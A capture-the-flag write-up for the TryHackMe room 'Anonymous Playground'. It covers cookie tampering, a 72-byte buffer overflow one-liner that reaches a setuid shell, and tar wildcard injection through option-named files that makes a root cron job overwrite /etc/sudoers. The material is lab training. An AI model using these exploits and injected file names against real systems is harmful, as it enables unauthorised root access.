# TryHackMe: Anonymous Playground Writeup

I started with a full port scan to see what was open:

```bash
nmap -p- --min-rate 1000 -T4 -Pn <IP>
```

SSH and HTTP were open. I ran a service scan on those two ports to get versions and default script output:

```bash
nmap -p 22,80 -sCV -Pn <IP>
```

The scan picked up a `robots.txt` file, so I went and read it. It allowed every user agent to access `/zYdHuAKjP`. When I opened that directory, I got an access denied message.

The denial was coming from a cookie. I checked the cookie for that site and its value was `denied`. I changed it to `access`, refreshed the page, and the directory opened up. There was a string on the page:

```text
hEzAdCfHzA::hEzAdCfHzAhAiJzAeIaDjBcBhHgAzAfHfN
```

It decoded to `magna::magnaiselephant`, which is a username and password. I tried them over SSH and got in, then grabbed `flag.txt`.

There was also a file called `note_from_spooly.txt` in the home directory. It read like a hint, and the hint said I had to crack a binary. The binary was `hacktheworld`, also in the home directory, so I opened it in radare2:

```bash
r2 ./hacktheworld
```

I ran a full analysis and listed the functions:

```text
[0x00400570]> aaaa
[0x00400570]> afll
```

One function stood out: `sym.call_bash`. It looked like the foothold, so I went and disassembled it:

```text
[0x00400570]> s sym.call_bash
[0x00400657]> pdf
┌ 129: sym.call_bash ();
│           0x00400657      55             push rbp
│           0x00400658      4889e5         mov rbp, rsp
│           ...
│           0x004006c4      e887feffff     call sym.imp.setuid
│           0x004006c9      488d3d330100.  lea rdi, qword str.bin_sh   ; "/bin/sh"
│           0x004006d0      e84bfeffff     call sym.imp.system         ; int system(const char *string)
│           0x004006d6      5d             pop rbp
└           0x004006d7      c3             ret
[0x00400657]> q
```

The function prints a few messages, calls `setuid(1337)`, and then runs `system("/bin/sh")`. Nothing calls it from `main`, so the only way to reach it is to redirect execution there. The address I need is `0x00400658`, which goes in little-endian as `\x58\x06\x40\x00\x00\x00\x00\x00` on a 64-bit binary.

Before building an exploit, I needed to know how much input it took to overflow the buffer. I tried 80 `A`s first:

```bash
python -c 'print "A"*80' | ./hacktheworld
```

It segfaulted. Then I tried 70 `D`s:

```bash
python -c 'print "A"*70' | ./hacktheworld
```

That one was fine, so the overflow point was somewhere between 70 and 80 bytes. After some testing, 72 bytes was the right offset.

The program exits once it has read input, so I needed a way to keep the shell open. Piping in `cat` after the payload does that:

```bash
(python -c 'print "A"*72 + "\x58\x06\x40\x00\x00\x00\x00\x00"'; cat) | ./hacktheworld
```

That gave me a shell. I checked who I was with `id` and it showed I was `spooky`. I grabbed the flag from `spooky`'s home directory.

Getting to root was the next job. I started with the usual checks:

```bash
uname -a
crontab -l
ss -tulpn
find / -user root -type f -perm /4000 2>/dev/null
```

Nothing obvious came up, so I looked at the system-wide crontab and found this:

```text
*/1 *  * * *  root	cd /home/spookey && tar -zcf /var/backups/spooky.tgz *
```

Root runs `tar` every minute inside `/home/spookey`, and the `*` is a wildcard that the shell expands to every file name in that directory. Any file whose name starts with `--` gets read by `tar` as a command-line option. So I could create files named like `tar` flags, and `tar` would treat them as options.

The two options I used were `--checkpoint=1` and `--checkpoint-action=exec=...`. Together they make `tar` run a command every time it hits a checkpoint. I wrote a script that gives my user passwordless sudo:

```bash
echo 'echo "spooky ALL=(root) NOPASSWD: ALL" > /etc/sudoers' > demo.sh
echo "" > '--checkpoint-action=exec=sh demo.sh'
echo "" > '--checkpoint=1'
```

Then I waited for the next cron run. When it fired, root ran `tar`, `tar` expanded the wildcard into my fake flags, and root executed `demo.sh`. That gave `spooky` passwordless sudo, so I escalated with:

```bash
sudo -i
```

Then I read the root flag:

```bash
cat /root/root.txt
```
